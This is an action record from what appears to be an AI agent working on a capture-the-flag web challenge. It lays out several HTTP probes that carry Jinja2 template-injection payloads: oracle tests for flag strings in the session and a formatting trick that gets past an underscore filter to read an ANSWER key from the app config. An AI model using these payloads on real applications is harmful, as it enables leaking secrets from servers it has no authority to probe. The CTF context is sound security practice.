# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: session含flag否定,range可用但oracle更强;转测flag变量是否定义及session大写FLAG检测

## Params

```json
{"@action":"tool_compose","human_readable_thought":"session含flag否定,range可用但oracle更强;转测flag变量是否定义及session大写FLAG检测","identifier":"session_and_flag_var_probes","next_movements":[{"id":"session_oracle_probe","op":"done"},{"id":"output_filter_detection","op":"doing"}],"server_name":"","tool_compose_payload":"[{\"call_id\":\"flag_var_defined\",\"tool_name\":\"do_http_request\",\"call_intent\":\"检测flag(小写)是否为已定义模板变量: {%if flag is defined%}{%print(1)%}{%endif%}{%print(7*7)%}\",\"depends_on\":[]},{\"call_id\":\"session_flag_upper\",\"tool_name\":\"do_http_request\",\"call_intent\":\"oracle检测session中是否含大写FLAG: {%if 'FLAG' in (session ~ '')%}{%print(1)%}{%endif%}{%print(7*7)%}\",\"depends_on\":[]},{\"call_id\":\"session_dasctf\",\"tool_name\":\"do_http_request\",\"call_intent\":\"oracle检测session中是否含DASCTF: {%if 'DASCTF' in (session ~ '')%}{%print(1)%}{%endif%}{%print(7*7)%}\",\"depends_on\":[]},{\"call_id\":\"session_0x\",\"tool_name\":\"do_http_request\",\"call_intent\":\"oracle检测session中是否含0x: {%if '0x' in (session ~ '')%}{%print(1)%}{%endif%}{%print(7*7)%}\",\"depends_on\":[]},{\"call_id\":\"config_answer_key\",\"tool_name\":\"do_http_request\",\"call_intent\":\"用动态格式化绕过下划线检测config中ANSWER键: {%print(('%(' ~ 'ANSWER' ~ ')s') % config)%}\",\"depends_on\":[]}]"}
```

